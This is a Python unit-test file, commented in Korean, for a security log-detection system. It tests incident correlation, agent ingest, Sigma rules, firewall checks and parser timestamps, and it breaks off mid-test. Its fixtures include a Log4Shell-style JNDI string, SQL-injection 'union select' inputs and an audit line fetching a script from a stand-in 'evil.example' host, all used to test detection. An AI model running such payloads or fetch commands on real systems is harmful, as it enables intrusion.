"""2차 점검에서 나온 탐지 쪽 문제의 재발 방지 시험.

사건 묶기(계정·서버 이름 맞추기), 에이전트 수신(k8s, auditd 대기열, 잠금, 서명 형식, 같은 이름의 에이전트),
Sigma(검사 범위 상한, 경보 묶기, 집계, Referer), 보안 설정 점검(nft), 파서(연말 시각, 시각 검증),
시간 창, 이상 행위, Windows 이벤트 수집기, 인코딩된 PowerShell 룰.

    python -m unittest tests.test_audit2_detect
"""
import json
import logging
import os
import shutil
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import uuid
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from fastapi import FastAPI  # noqa: E402
from fastapi.testclient import TestClient  # noqa: E402

from sels import agent_api, anomaly, collectors, parsers, sigma  # noqa: E402
from sels.agent_api import AgentRegistry, make_router, sign_request  # noqa: E402
from sels.anomaly import AnomalyDetector  # noqa: E402
from sels.engine import Engine  # noqa: E402
from sels.incidents import IncidentTracker, norm_host, norm_user  # noqa: E402
from sels.models import Alert, Event  # noqa: E402
from sels.parsers import AuditdParser, WebParser, parse_auditd, parse_journal, parse_syslog, parse_winevent  # noqa: E402
from sels.rules import Detector, Window  # noqa: E402
from sels.sca import nft_input_filtered  # noqa: E402

DAY = 86400


def ids(alerts):
    return [a.rule_id for a in alerts]


class _Null:
    enabled = False

    def submit(self, *a, **k):
        pass

    def on_alert(self, *a, **k):
        pass


class _Store:
    def __init__(self):
        self.alerts, self.bumps = [], []

    def insert_alert(self, a):
        self.alerts.append(a)
        return len(self.alerts)

    def bump_alert(self, alert_id, a):
        self.bumps.append(alert_id)


def mk_alert(category, src_ip=None, user=None, host="PC1", rule="r.x", ts=None):
    return Alert(rule_id=rule, title=rule, severity=3, category=category, mitre="", src_ip=src_ip, user=user,
                 host=host, source="winevent", ts=time.time() if ts is None else ts)


# ====================================================================== 1. 사건 묶기: 계정·서버 이름 맞추기
class TestIncidentNames(unittest.TestCase):
    def setUp(self):
        self.store = _Store()
        self.eng = Engine({}, self.store, _Null(), _Null())
        self.inc = IncidentTracker(sqlite3.connect(":memory:", check_same_thread=False), threading.RLock(), self.eng)
        self.eng.alert_hooks.append(self.inc.hook)

    def test_normalisers(self):
        for v in ("kim", "CORP\\kim", "kim@corp.local", "KIM", "CORP\\Kim@corp.local", " corp/kim "):
            self.assertEqual(norm_user(v), "kim", v)
        for v in ("PC1", "pc1.corp.local", "PC1.CORP.LOCAL.", " pc1 "):
            self.assertEqual(norm_host(v), "pc1", v)
        self.assertEqual(norm_host("10.0.0.5"), "10.0.0.5")      # 주소로 적힌 서버 이름은 자르지 않는다
        self.assertEqual(norm_user(None), "")
        self.assertEqual(norm_host(None), "")

    def test_domain_user_alert_joins_the_login_address(self):
        ip = "203.0.113.9"
        first = self.eng.raise_alert(mk_alert("initial-access", src_ip=ip))
        # 로그인 이벤트(4624)는 계정만 적는다
        ev = parse_winevent({"Channel": "Security", "Id": 4624, "Provider": "Microsoft-Windows-Security-Auditing",
                             "Host": "PC1.corp.local",
                             "Data": {"LogonType": "3", "TargetUserName": "kim", "IpAddress": ip}})
        ev.host = "PC1.corp.local"
        self.inc.on_event(ev)
        # Sysmon 경보는 도메인까지, 서버는 짧은 이름으로 적는다
        a2 = self.eng.raise_alert(mk_alert("execution", user="CORP\\kim", host="PC1"))
        a3 = self.eng.raise_alert(mk_alert("persistence", user="kim@corp.local", host="pc1.CORP.local", rule="r.y"))
        inc = self.inc.incident_for(a2)
        self.assertEqual(inc["key"], "ip:" + ip)
        self.assertEqual(inc["id"], self.inc.incident_for(first)["id"])
        self.assertEqual(inc["id"], self.inc.incident_for(a3)["id"])
        self.assertTrue({first, a2, a3} <= set(inc["alert_ids"]))
        for stage in ("초기 침투", "실행", "지속성"):
            self.assertIn(stage, inc["stages"])
        self.assertEqual(inc["chain"], " → ".join(inc["stages"]))

    def test_incident_for_accepts_alert_dict(self):
        ip = "198.51.100.20"
        self.eng.raise_alert(mk_alert("initial-access", src_ip=ip))
        self.inc.note_login(ip, "kim", "PC1")
        self.eng.raise_alert(mk_alert("execution", user="CORP\\kim", host="PC1.corp.local"))
        # 번호 없이 주소·계정·서버만으로도 (로그인 연결로 합쳐진 사건까지) 찾는다
        self.assertEqual(self.inc.incident_for({"src_ip": ip})["key"], "ip:" + ip)
        got = self.inc.incident_for({"user": "kim@corp.local", "host": "pc1", "src_ip": None})
        self.assertEqual(got["key"], "ip:" + ip)
        self.assertIn("실행", got["stages"])
        self.assertEqual(self.inc.incident_for({"id": 2, "user": "x", "host": "y"})["key"], "ip:" + ip)
        # 연결이 없는 계정의 경보는 그 계정의 사건
        own = self.eng.raise_alert(mk_alert("execution", user="lee", host="PC2"))
        self.assertEqual(self.inc.incident_for({"user": "lee", "host": "PC2"})["key"], "user:lee@PC2")
        self.assertEqual(self.inc.incident_for(own)["key"], "user:lee@PC2")
        self.assertIsNone(self.inc.incident_for({"user": "nobody", "host": "PC9"}))
        self.assertIsNone(self.inc.incident_for(99999))
        self.assertIsNone(self.inc.incident_for({}))
        self.assertIsNone(self.inc.incident_for(None))

    def test_other_user_or_host_is_not_joined(self):
        ip = "198.51.100.21"
        self.eng.raise_alert(mk_alert("initial-access", src_ip=ip))
        self.inc.note_login(ip, "kim", "PC1")
        a = self.eng.raise_alert(mk_alert("execution", user="CORP\\kimchi", host="PC1"))
        b = self.eng.raise_alert(mk_alert("execution", user="CORP\\kim", host="PC11", rule="r.z"))
        self.assertEqual(self.inc.incident_for(a)["key"], "user:CORP\\kimchi@PC1")
        self.assertEqual(self.inc.incident_for(b)["key"], "user:CORP\\kim@PC11")


# ====================================================================== 2. 에이전트 수신
class _AgentBase(unittest.TestCase):
    CFG = {"agents": {"max_batch_events": 100, "rate_limit_requests_per_min": 10000}}

    def setUp(self):
        self.conn = sqlite3.connect(":memory:", check_same_thread=False)
        self.lock = threading.RLock()
        self.engine = Engine({}, _Store(), _Null(), _Null())
        self.events = []
        self.engine.event_hooks.append(self.events.append)
        self.reg = AgentRegistry(self.conn, self.lock, cfg=self.CFG)
        self.app = FastAPI()
        self.app.include_router(make_router(self.reg, self.engine, _Null(), self.CFG))
        self.client = TestClient(self.app)

    def enroll(self, hostname="web01"):
        tok = self.reg.create_enroll_token(3600)["token"]
        d = self.reg.enroll(tok, hostname, "Linux", "1.0", "127.0.0.1")
        return d["agent_id"], d["secret"]

    def ingest(self, aid, secret, events, client=None):
        body = json.dumps({"events": events}).encode()
        ts, nonce = int(time.time()), uuid.uuid4().hex
        h = {"X-Agent-Id": aid, "X-Timestamp": str(ts), "X-Nonce": nonce, "Content-Type": "application/json",
             "X-Signature": sign_request(secret, "POST", "/api/agent/ingest", ts, nonce, body)}
        return (client or self.client).post("/api/agent/ingest", content=body, headers=h)


class TestAgentIngest(_AgentBase):
    def test_every_agent_file_kind_is_accepted(self):
        import importlib.util
        spec = importlib.util.spec_from_file_location("sels_agent_r2", os.path.join(ROOT, "agent", "sels_agent.py"))
        ag = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(ag)
        for kind in ag.FILE_KINDS:
            self.assertIn(kind, agent_api.LINE_KINDS, kind)
            parsers.make_parser(kind)

    def test_k8s_audit_line_reaches_the_engine(self):
        aid, secret = self.enroll("k8s-cp1")
        line = json.dumps({"kind": "Event", "apiVersion": "audit.k8s.io/v1", "stage": "ResponseComplete",
                           "verb": "create", "user": {"username": "eve"}, "sourceIPs": ["203.0.113.4"],
                           "objectRef": {"resource": "pods", "subresource": "exec", "namespace": "prod", "name": "db"},
                           "responseStatus": {"code": 101}})
        r = self.ingest(aid, secret, [{"kind": "k8s", "line": line, "src": "a1"}])
        self.assertEqual((r.status_code, r.json()["accepted"], r.json()["rejected"]), (200, 1, 0), r.text)
        self.assertEqual([(e.source, e.host, e.user, e.fields["agent_id"]) for e in self.events],
                         [("k8s", "k8s-cp1", "eve", aid)])

    def test_all_auditd_events_finished_by_one_line_are_delivered(self):
        aid, secret = self.enroll("db01")
        t = int(time.time()) - 100
        sysc = ('type=SYSCALL msg=audit({t}.000:{n}): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=2{n} '
                'auid=1000 uid=0 comm="tool{n}" exe="/usr/bin/tool{n}" key="exec"')
        lines = [sysc.format(t=t, n=n) for n in (1, 2, 3)]
        # 5초 뒤의 줄 하나가 앞의 세 사건을 한꺼번에 끝낸다 (자기 자신도 한 줄짜리 사건)
        lines.append(f"type=USER_LOGIN msg=audit({t + 5}.000:4): pid=9 uid=0 auid=1000 ses=1 "
                     "msg='op=login acct=\"kim\" exe=\"/usr/sbin/sshd\" hostname=? addr=203.0.113.9 "
                     "terminal=ssh res=success'")
        r = self.ingest(aid, secret, [{"kind": "auditd", "line": ln, "src": "f1", "host": "spoof"} for ln in lines])
        self.assertEqual(r.json()["accepted"], 4, r.text)
        got = sorted(e.fields["audit_id"].split(":")[1] for e in self.events if e.source == "auditd")
        self.assertEqual(got, ["1", "2", "3", "4"])              # 예전에는 하나만 나오고 나머지는 다음 줄을 기다렸다
        for e in self.events:
            self.assertEqual((e.host, e.fields["agent_id"], e.fields["reported_host"]), ("db01", aid, "spoof"))

    def test_stateful_parser_is_not_entered_by_two_requests_at_once(self):
        aid, secret = self.enroll("web02")

        class Slow:
            inside, overlap, calls = 0, False, 0

            def __call__(self, line, host=None):
                Slow.inside += 1
                Slow.calls += 1
                if Slow.inside > 1:
                    Slow.overlap = True
                time.sleep(0.01)
                Slow.inside -= 1
                return None

        errs = []

        def worker():
            try:
                c = TestClient(self.app)
                for _ in range(3):
                    r = self.ingest(aid, secret, [{"kind": "auth", "line": "x", "src": "s1"}] * 4, client=c)
                    if r.status_code != 200:
                        errs.append(r.text)
            except Exception as e:  # noqa: BLE001
                errs.append(repr(e))

        with mock.patch.object(agent_api, "make_parser", lambda kind: Slow()):
            ths = [threading.Thread(target=worker) for _ in range(4)]
            for th in ths:
                th.start()
            for th in ths:
                th.join(60)
        self.assertEqual(errs, [])
        self.assertEqual(Slow.calls, 48)
        self.assertFalse(Slow.overlap, "같은 에이전트·같은 출처의 파서에 두 요청이 동시에 들어갔다")


class TestAgentRegistryFixes(_AgentBase):
    def test_pull_reply_with_non_ascii_signature_is_rejected_normally(self):
        aid, secret = self.enroll("pull01")
        agent = dict(self.reg.get_agent(aid))
        agent.update(pull_url="https://10.0.0.9:8788", pull_fp="A" * 64)
        for bad in ("é" * 64, "서명", "", "zz", "0" * 63, None):
            hdr = {"x-timestamp": "1"}
            if bad is not None:
                hdr["x-signature"] = bad
            with mock.patch.object(agent_api, "pinned_post", lambda *a, **k: (200, dict(hdr), b"{}")):
                with self.assertRaises(PermissionError, msg=repr(bad)):
                    self.reg.pull_once(agent)

    def test_pull_reply_with_good_signature_still_works(self):
        aid, secret = self.enroll("pull02")
        agent = dict(self.reg.get_agent(aid))
        agent.update(pull_url="https://10.0.0.9:8788", pull_fp="A" * 64)

        def fake(url, fp, path, headers, body, timeout=None):
            data = b'{"results": []}'
            sig = sign_request(secret, "AGT", path, "123", headers["X-Nonce"], data)
            return 200, {"x-timestamp": "123", "x-signature": sig.upper()}, data

        with mock.patch.object(agent_api, "pinned_post", fake):
            self.assertEqual(self.reg.pull_once(agent)["agent_id"], aid)

    def test_shared_short_hostname_is_ambiguous(self):
        a1, _ = self.enroll("web01.a.example")
        a2, _ = self.enroll("web01.b.example")
        a3, _ = self.enroll("db01.a.example")
        with self.assertLogs("sels.agents", level="WARNING"):
            self.assertIsNone(self.reg.find_by_hostname("web01"))          # 둘 중 아무거나 고르지 않는다
        self.assertIsNone(self.reg.find_by_hostname("WEB01.c.example"))
        self.assertEqual(self.reg.find_by_hostname("web01.b.example")["id"], a2)   # 전체 이름이 같으면 그 하나
        self.assertEqual(self.reg.find_by_hostname("WEB01.A.EXAMPLE")["id"], a1)
        self.assertEqual(self.reg.find_by_hostname("db01")["id"], a3)      # 하나뿐이면 예전처럼
        self.assertEqual(self.reg.find_by_hostname("DB01.other")["id"], a3)
        self.assertIsNone(self.reg.find_by_hostname("nope"))
        self.assertIsNone(self.reg.find_by_hostname(""))


# ====================================================================== 3·4·7·11. Sigma
def sigma_engine(body: str):
    d = tempfile.mkdtemp()
    with open(os.path.join(d, "r.yml"), "w", encoding="utf-8", newline="\n") as f:
        f.write(body)
    eng = sigma.SigmaEngine([d], min_level="low")
    assert eng.load()["loaded"] == 1
    return eng


UNION_RULE = ("title: union select\nid: 22222222-2222-3333-4444-555555555555\nlevel: high\n"
              "logsource:\n  category: webserver\ndetection:\n  sel:\n    c-uri|re: '(?i)union\\s+select'\n"
              "  condition: sel\n")


def web_event(uri, ip=None, ts=None):
    ev = Event(source="web", host="web01", message="GET", raw="GET (long)", src_ip=ip,
               fields={"decoded": uri, "path": uri, "method": "GET", "status": 200, "ua": "Mozilla/5.0"})
    if ts is not None:
        ev.ts = ts
    return ev


class TestSigmaScanCap(unittest.TestCase):
    @staticmethod
    def ctx_for(pattern, value):
        fn = sigma.compile_item("f", ["re"], [pattern])
        ctx = sigma._Ctx(Event(source="x", host="h", message="", raw=""), {"f": value})
        return fn(ctx), ctx

    def test_part_beyond_scan_cap_is_marked_unchecked(self):
        pat = r"(?i)union\s+select"
        hidden = "A" * 100000 + " union select " + "B" * 100000   # 앞쪽 범위와 맨 끝 창 사이에 숨긴 것
        hit, ctx = self.ctx_for(pat, hidden)
        self.assertFalse(hit)                                     # 범위 상한 때문에 찾지 못한다 (비용 상한)
        self.assertIsNotNone(ctx.trunc, "보지 못한 부분이 있는데 표시가 없다")
        self.assertEqual(ctx.trunc[0], len(hidden))
        self.assertLess(ctx.trunc[1], 100000)
        # 다 본 값에는 표시가 없다
        for v in ("A" * 300, "A" * 9000, "A" * 30000, "A" * (sigma.RE_SCAN_CAP + 4000)):
            hit, ctx = self.ctx_for(pat, v)
            self.assertFalse(hit)
            self.assertIsNone(ctx.trunc, len(v))
        # 찾았으면 표시할 것이 없다
        hit, ctx = self.ctx_for(pat, "A" * 200000 + " union select " + "B" * 100)
        self.assertTrue(hit)
        self.assertIsNone(ctx.trunc)

    def test_cost_stays_bounded(self):
        fn = sigma.compile_item("f", ["re"], [r"(?i)union\s+select"])
        ctxs = [sigma._Ctx(Event(source="x", host="h", message="", raw=""), {"f": "A" * n})
                for n in (300000, 1000000)]
        best = 9.0
        for _ in range(3):
            t0 = time.perf_counter()
            for c in ctxs:
                fn(c)
            best = min(best, time.perf_counter() - t0)
        self.assertLess(best, 0.25)

    def test_engine_raises_unchecked_alert_and_folds_repeats(self):
        sig = sigma_engine(UNION_RULE)
        store = _Store()
        eng = Engine({"detection": {"suppress_seconds": 300}}, store, _Null(), _Null())
        descs = set()
        for pad in (100000, 120000, 150000):                     # 길이가 다른 같은 종류의 이벤트 (주소·계정 없음)
            got = sig.process(web_event("/q?" + "A" * pad + " union select " + "B" * pad))
            self.assertEqual(ids(got), ["sigma.unchecked_long_value"])
            self.assertFalse(got[0].block)
            self.assertIn(str(pad * 2 + len("/q? union select ")), got[0].samples[0])   # 숫자는 표본에
            descs.add(got[0].description)
            eng.raise_alert(got[0])
        self.assertEqual(len(descs), 1, "설명에 매번 달라지는 숫자가 있으면 같은 일이 여러 경보로 쪼개진다")
        self.assertEqual((len(store.alerts), len(store.bumps)), (1, 2))
        self.assertEqual(sig.process(web_event("/q?" + "A" * 3000)), [])
        self.assertIn("sigma.22222222-2222-3333-4444-555555555555",
                      ids(sig.process(web_event("/q?" + "A" * 20000 + " union select " + "B" * 20000))))

    def test_docstring_states_the_boundary_limit(self):
        self.assertIn("알려진 한계", sigma._re_search_bounded.__doc__)


class TestSigmaAggregationOrder(unittest.TestCase):
    RULE = ("title: many hits\nid: 33333333-2222-3333-4444-555555555555\nlevel: medium\n"
            "logsource:\n  category: webserver\ndetection:\n  sel:\n    c-uri|contains: '/login'\n"
            "  timeframe: 1m\n  condition: sel | count() by c-ip > 2\n")
    DISTINCT = ("title: many users\nid: 44444444-2222-3333-4444-555555555555\nlevel: medium\n"
                "logsource:\n  category: webserver\ndetection:\n  sel:\n    c-uri|contains: '/login'\n"
                "  timeframe: 1m\n  condition: sel | count(cs-username) by c-ip > 2\n")
    T = 1_796_000_000.0

    def feed(self, eng, times, ip="203.0.113.7", users=None):
        out = []
        for i, t in enumerate(times):
            ev = web_event("/login", ip=ip, ts=self.T + t)
            if users:
                ev.user = users[i]
            out.append(len(eng.process(ev)))
        return out

    def test_in_order_behaviour_is_unchanged(self):
        self.assertEqual(self.feed(sigma_engine(self.RULE), [0, 10, 20]), [0, 0, 1])
        self.assertEqual(self.feed(sigma_engine(self.RULE), [0, 10, 80, 90, 100]), [0, 0, 0, 0, 1])
        self.assertEqual(self.feed(sigma_engine(self.RULE), [0, 59, 61, 119.5]), [0, 0, 0, 0])
        self.assertEqual(self.feed(sigma_engine(self.RULE), [0, 30, 60]), [0, 0, 0])   # 정확히 창 길이는 창 밖

    def test_late_old_event_is_not_counted_with_new_ones(self):
        # 10분 전 일이 늦게 도착했다: 지금의 두 번과 합쳐 세 번이 되면 안 된다
        self.assertEqual(self.feed(sigma_engine(self.RULE), [600, -5, 610]), [0, 0, 0])
        self.assertEqual(self.feed(sigma_engine(self.RULE), [600, 610, -5, -900, 5000]), [0, 0, 0, 0, 0])
        self.assertEqual(self.feed(sigma_engine(self.RULE), [600, -5, 610, 620]), [0, 0, 0, 1])

    def test_reversed_arrival_still_counts(self):
        self.assertEqual(self.feed(sigma_engine(self.RULE), [20, 10, 0]), [0, 0, 1])
        self.assertEqual(self.feed(sigma_engine(self.RULE), [700, 5, 0, 3]), [0, 0, 0, 1])   # 밀린 묶음도 센다

    def test_distinct_values(self):
        e = sigma_engine(self.DISTINCT)
        self.assertEqual(self.feed(e, [0, 10, 20, 30], users=["a", "b", "a", "c"]), [0, 0, 0, 1])
        e = sigma_engine(self.DISTINCT)
        self.assertEqual(self.feed(e, [600, -5, 610], users=["a", "b", "c"]), [0, 0, 0])
        e = sigma_engine(self.DISTINCT)
        self.assertEqual(self.feed(e, [20, 10, 0], users=["a", "b", "c"]), [0, 0, 1])

    def test_memory_is_bounded(self):
        e = sigma_engine(self.RULE)
        rule = e.rules[0]
        for k in range(3000):                                    # 창 밖으로 띄엄띄엄, 순서도 뒤섞어
            self.feed(e, [k * 100 if k % 2 else -k * 100])
        g = next(iter(rule.agg._groups.values()))
        self.assertLessEqual(len(g[0]), rule.agg.need + 16)


class TestSigmaReferer(unittest.TestCase):
    def test_decoded_referer_is_visible_to_rules(self):
        line = ('203.0.113.10 - - [02/Dec/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 12 '
                '"http://x.example/?q=%24%7Bjndi%3Aldap%3A%2F%2Fevil%7D" "Mozilla/5.0"')
        ev = WebParser()(line)
        _, flat = sigma._view_web(ev)
        for k in ("cs-referer", "cs-referrer", "c-referer"):
            self.assertIn("${jndi:ldap://evil}", flat[k], k)
        self.assertIn("%24%7Bjndi", flat["cs-referer-raw"])
        rule = ("title: jndi in referer\nid: 55555555-2222-3333-4444-555555555555\nlevel: high\n"
                "logsource:\n  category: webserver\ndetection:\n  sel:\n    cs-referer|contains: '${jndi:'\n"
                "  condition: sel\n")
        self.assertEqual(len(sigma_engine(rule).process(ev)), 1)
        raw_rule = rule.replace("cs-referer|contains: '${jndi:'", "cs-referer-raw|contains: '%24%7Bjndi'")
        self.assertEqual(len(sigma_engine(raw_rule).process(ev)), 1)
        plain = WebParser()(line.replace('"http://x.example/?q=%24%7Bjndi%3Aldap%3A%2F%2Fevil%7D"', '"-"'))
        self.assertNotIn("cs-referer", sigma._view_web(plain)[1])


# ====================================================================== 5. 보안 설정 점검: nft input 필터
NFT_OWN = """table inet sels {
\tset blocked4 {
\t\ttype ipv4_addr
\t\tflags timeout
\t\telements = { 198.51.100.7 timeout 1h expires 59m10s,
\t\t\t     203.0.113.5 timeout 1h }
\t}
\tset blocked6net {
\t\ttype ipv6_addr
\t\tflags interval,timeout
\t}
\tchain input {
\t\ttype filter hook input priority -10; policy accept;
\t\tip saddr @blocked4 counter drop
\t\tip6 saddr @blocked6net counter drop
\t}
\tchain output {
\t\ttype filter hook output priority -10; policy accept;
\t}
}
"""
NFT_DISTRO = """table inet firewalld {
\tset allowed_admin {
\t\ttype ipv4_addr
\t\telements = { 10.0.0.1,
\t\t\t     10.0.0.2 }
\t}
\tmap portmap {
\t\ttype inet_service : verdict
\t}
\tchain input {
\t\ttype filter hook input priority filter; policy drop;
\t\tct state established,related accept
\t\tiifname "lo" accept
\t\ttcp dport { 22, 443 } accept
\t}
}
"""
NFT_DISTRO_REJECT = """table inet filter {
\tset good { type ipv4_addr; }
\tchain input {
\t\ttype filter hook input priority 0; policy accept;
\t\tct state established,related accept
\t\tjump in_public
\t}
\tchain in_public {
\t\ttcp dport 22 accept
\t\treject with icmpx type admin-prohibited
\t}
}
"""
NFT_OPEN_WITH_SET = """table inet filter {
\tset good {
\t\ttype ipv4_addr
\t\telements = { 10.0.0.1 }
\t}
\tchain input {
\t\ttype filter hook input priority 0; policy accept;
\t\ttcp dport 22 log prefix "drop: " accept comment "no drop; just log }"
\t}
\tchain forward {
\t\ttype filter hook forward priority 0; policy drop;
\t}
}
"""
NFT_ONE_OWN = ("table inet sels { set blocked4 { type ipv4_addr; flags timeout; elements = { 203.0.113.5 } } "
               "chain input { type filter hook input priority -10; policy accept; ip saddr @blocked4 drop; } }")
NFT_ONE_DISTRO = ("table inet filter { set s { type ipv4_addr; elements = { 10.0.0.1, 10.0.0.2 } } "
                  "chain input { type filter hook input priority 0; policy drop; tcp dport { 22, 80 } accept; } }")
NFT_ONE_OPEN = ("table ip filter { set s { type ipv4_addr; } "
                "chain input { type filter hook input priority 0; policy accept; tcp dport 22 accept; } "
                "chain forward { type filter hook forward priority 0; policy drop; } }")


class TestNftInputFiltered(unittest.TestCase):
    def test_own_table_alone_is_not_a_firewall(self):
        self.assertFalse(nft_input_filtered(NFT_OWN))
        self.assertFalse(nft_input_filtered(NFT_ONE_OWN))
        for name in ("sels_agent", "sels_isolate"):
            self.assertFalse(nft_input_filtered(NFT_OWN.replace("inet sels ", f"inet {name} ")), name)
            self.assertFalse(nft_input_filtered(NFT_ONE_OWN.replace("inet sels ", f"inet {name} ")), name)
        # 격리 테이블이 policy drop 이어도 호스트 방화벽으로 세지 않는다
        iso = NFT_ONE_DISTRO.replace("inet filter", "inet sels_isolate")
        self.assertFalse(nft_input_filtered(iso))

    def test_set_before_input_chain_does_not_hide_the_chain(self):
        self.assertTrue(nft_input_filtered(NFT_DISTRO))          # 예전에는 set 의 '}' 에서 테이블이 끝난 줄 알았다
        self.assertTrue(nft_input_filtered(NFT_DISTRO_REJECT))
        self.assertTrue(nft_input_filtered(NFT_ONE_DISTRO))

    def test_both_together_in_either_order(self):
        for own in (NFT_OWN, NFT_ONE_OWN):
            for distro in (NFT_DISTRO, NFT_ONE_DISTRO, NFT_DISTRO_REJECT):
                self.assertTrue(nft_input_filtered(own + "\n" + distro))
                self.assertTrue(nft_input_filtered(distro + "\n" + own))

    def test_open_input_stays_not_filtered(self):
        self.assertFalse(nft_input_filtered(NFT_OPEN_WITH_SET))  # 설명 글의 'drop', forward 의 drop 은 세지 않는다
        self.assertFalse(nft_input_filtered(NFT_ONE_OPEN))
        self.assertFalse(nft_input_filtered(NFT_OWN + NFT_OPEN_WITH_SET + NFT_ONE_OPEN))
        self.assertFalse(nft_input_filtered(""))
        self.assertFalse(nft_input_filtered("table inet filter {\n}\n"))
        # 다른 테이블 이름이 비슷해도(sels2) 우리 것이 아니면 평소대로 본다
        self.assertTrue(nft_input_filtered(NFT_ONE_DISTRO.replace("inet filter", "inet sels2")))

    def test_unbalanced_or_odd_text_does_not_crash(self):
        for text in ("}}}}", "table inet x {", "chain input { policy drop; }", 'table inet x { chain input { "',
                     "{" * 2000, NFT_DISTRO[:120], "# only a comment\n"):
            self.assertIn(nft_input_filtered(text), (True, False))
        self.assertFalse(nft_input_filtered("chain input { type filter hook input priority 0; policy drop; }"))


# ====================================================================== 6. 파서: 연말 시각, 시각 검증
class TestParserTimestamps(unittest.TestCase):
    def test_year_end_clock_slightly_ahead(self):
        now = time.mktime((2026, 12, 31, 23, 59, 55, 0, 0, -1))
        want = time.mktime((2027, 1, 1, 0, 0, 10, 0, 0, -1))
        self.assertEqual(parsers.parse_bsd_ts("Jan  1 00:00:10", now), want)
        self.assertIsNotNone(parsers.sane_ts(parsers.parse_bsd_ts("Jan  1 00:00:10", now), now))
        # 평소의 경우는 그대로
        self.assertEqual(parsers.parse_bsd_ts("Dec 31 23:59:50", now), time.mktime((2026, 12, 31, 23, 59, 50, 0, 0, -1)))
        jan = time.mktime((2027, 1, 1, 0, 0, 30, 0, 0, -1))
        self.assertEqual(parsers.parse_bsd_ts("Dec 31 23:59:50", jan), time.mktime((2026, 12, 31, 23, 59, 50, 0, 0, -1)))
        june = time.mktime((2026, 6, 15, 12, 0, 0, 0, 0, -1))
        self.assertEqual(parsers.parse_bsd_ts("Jan  1 00:00:10", june), time.mktime((2026, 1, 1, 0, 0, 10, 0, 0, -1)))
        # 내년으로 읽어도 허용 범위를 넘는 미래면 내년으로 보지 않는다 (12월 초에 읽는 1월 줄은 올해 1월의 옛 로그)
        dec1 = time.mktime((2026, 12, 1, 0, 0, 0, 0, 0, -1))
        self.assertEqual(parsers.parse_bsd_ts("Jan  1 00:00:10", dec1), time.mktime((2026, 1, 1, 0, 0, 10, 0, 0, -1)))

    def test_absurd_audit_timestamp_is_not_used(self):
        t0 = time.time()
        ev = parse_auditd("type=USER_LOGIN msg=audit(99999999999.000:5): pid=1 uid=0 auid=1000 "
                          "msg='op=login acct=\"kim\" addr=203.0.113.9 res=success'")
        self.assertLess(abs(ev.ts - t0), 30)
        self.assertEqual(ev.fields["audit_id"], "99999999999.000:5")   # 원래 값은 필드에 남는다
        ev = parse_auditd("type=USER_LOGIN msg=audit(1.000:6): pid=1 uid=0 auid=1000 msg='op=login acct=\"kim\"'")
        self.assertLess(abs(ev.ts - t0), 30)
        good = float(int(t0) - 3600)
        ev = parse_auditd(f"type=USER_LOGIN msg=audit({good:.3f}:7): pid=1 uid=0 auid=1000 msg='op=login acct=\"kim\"'")
        self.assertEqual(ev.ts, good)

    def test_absurd_journal_timestamp_is_not_used(self):
        t0 = time.time()
        rec = {"MESSAGE": "Failed password for root from 203.0.113.5 port 22 ssh2", "SYSLOG_IDENTIFIER": "sshd",
               "_HOSTNAME": "web01", "__REALTIME_TIMESTAMP": str(99999999999 * 10 ** 6)}
        self.assertLess(abs(parse_journal(rec).ts - t0), 30)
        rec["__REALTIME_TIMESTAMP"] = "9" * 40
        self.assertLess(abs(parse_journal(rec).ts - t0), 30)
        good = int(t0) - 600
        rec["__REALTIME_TIMESTAMP"] = str(good * 10 ** 6)
        self.assertEqual(parse_journal(rec).ts, float(good))

    def test_absurd_audit_line_does_not_cut_later_events_short(self):
        t = int(time.time()) - 100
        p = AuditdParser()
        out = []

        def feed(line):
            ev = p(line)
            while ev is not None:
                out.append(ev)
                ev = p.pop_ready()

        feed("type=USER_LOGIN msg=audit(99999999999.000:1): pid=1 uid=0 auid=1000 msg='op=login acct=\"x\"'")
        feed(f'type=SYSCALL msg=audit({t}.000:2): arch=c000003e syscall=59 success=yes exit=0 pid=5 auid=1000 '
             'uid=0 comm="curl" exe="/usr/bin/curl" key="exec"')
        feed(f'type=SYSCALL msg=audit({t}.000:3): arch=c000003e syscall=59 success=yes exit=0 pid=6 auid=1000 '
             'uid=0 comm="sh" exe="/bin/sh" key="exec"')
        feed(f'type=EXECVE msg=audit({t}.000:2): argc=2 a0="curl" a1="http://evil.example/x.sh"')
        feed(f"type=EOE msg=audit({t}.000:2): ")
        ev2 = [e for e in out if e.fields["audit_id"].endswith(":2")]
        self.assertEqual(len(ev2), 1)
        self.assertEqual(ev2[0].fields.get("cmd"), "curl http://evil.example/x.sh")   # 명령줄을 잃지 않는다

    def test_absurd_timestamp_does_not_silence_rate_counting(self):
        d = AnomalyDetector(sqlite3.connect(":memory:"), threading.RLock(), {"anomaly": {"save_interval": 1e9}})
        d.process(parse_auditd("type=USER_LOGIN msg=audit(99999999999.000:5): pid=1 uid=0 auid=1000 "
                               "msg='op=login acct=\"kim\"'"))
        good = int(time.time())
        for n in range(5):
            d.process(parse_auditd(f"type=USER_LOGIN msg=audit({good}.000:{10 + n}): pid=1 uid=0 auid=1000 "
                                   "msg='op=login acct=\"kim\"'"))
        self.assertGreaterEqual(d.rate["auditd"]["cur"], 5)      # 예전에는 먼 미래의 분에 묶여 그 뒤로 세지 않았다


# ====================================================================== 7. 시간 창 (내장 룰)
class TestWindowOrder(unittest.TestCase):
    def test_in_order_is_unchanged(self):
        w = Window()
        self.assertEqual([len(w.add("k", t, 60, t)) for t in (0, 10, 20, 70, 81, 200)], [1, 2, 3, 3, 2, 1])
        self.assertEqual(len(w.get("k", 259, 60)), 1)
        self.assertEqual(len(w.get("k", 261, 60)), 0)
        self.assertEqual(len(w.get("none", 0, 60)), 0)

    def test_late_old_entry_is_not_counted_later(self):
        w = Window()
        for _ in range(3):
            w.add("k", 1000, 60)
        self.assertEqual(len(w.add("k", 400, 60)), 1)            # 10분 전 일이 늦게 왔다: 그 창에는 자기뿐
        self.assertEqual(len(w.add("k", 1010, 60)), 4)           # 예전에는 5 (뒤에 남은 옛 기록까지 셈)
        self.assertEqual(len(w.get("k", 1010, 60)), 4)
        self.assertEqual(len(w.get("k", 401, 60)), 0)            # 순서대로 온 1010 이 옛 기록을 잘라 냈다

    def test_reversed_arrival_still_reaches_threshold(self):
        w = Window()
